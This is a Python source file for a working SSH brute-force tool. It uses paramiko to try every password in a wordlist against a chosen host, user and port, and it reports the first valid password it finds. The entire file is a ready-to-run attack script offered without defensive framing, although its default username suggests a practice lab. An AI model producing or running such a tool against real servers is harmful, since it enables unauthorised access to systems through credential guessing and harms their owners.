import argparse
import sys
import time

import paramiko
from paramiko.ssh_exception import AuthenticationException


def parse_args():
    parser = argparse.ArgumentParser(
        description="Brute force an SSH login using a password list.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    parser.add_argument("host", help="SSH server address")
    parser.add_argument("-u", "--username", default="notroot", help="Username to attack")
    parser.add_argument("-p", "--port", type=int, default=22, help="SSH server port")
    parser.add_argument(
        "-P",
        "--password-file",
        default="sshloginpasswords.txt",
        help="File containing passwords (one per line)",
    )
    parser.add_argument("-t", "--timeout", type=float, default=3.0, help="Connection timeout in seconds")
    parser.add_argument("--delay", type=float, default=0.0, help="Seconds to wait between attempts")
    return parser.parse_args()


def load_passwords(path):
    try:
        with open(path, "r", encoding="utf-8") as f:
            passwords = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"[!] Password file not found: {path}")
        sys.exit(1)
    return passwords


def brute_force(host, username, port, passwords, timeout, delay):
    attempts = 0
    for password in passwords:
        attempts += 1
        try:
            with paramiko.SSHClient() as client:
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                print(f"[{attempts}] Trying password: '{password}'")
                client.connect(
                    hostname=host,
                    port=port,
                    username=username,
                    password=password,
                    timeout=timeout,
                    banner_timeout=timeout,
                    auth_timeout=timeout,
                    allow_agent=False,
                    look_for_keys=False,
                )
            print(f"[+] VALID PASSWORD FOUND: '{password}'")
            return True
        except AuthenticationException:
            print(f"[X] Invalid password: '{password}'")
        except (paramiko.SSHException, OSError) as e:
            print(f"[!] Connection error: {e}")
            break
        if delay:
            time.sleep(delay)
    print("[-] No valid password found")
    return False


def main():
    args = parse_args()
    passwords = load_passwords(args.password_file)
    if not passwords:
        print("[!] Password list is empty")
        sys.exit(1)
    print(f"[*] Target: {args.username}@{args.host}:{args.port} ({len(passwords)} passwords)")
    success = brute_force(args.host, args.username, args.port, passwords, args.timeout, args.delay)
    sys.exit(0 if success else 1)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        sys.exit(130)
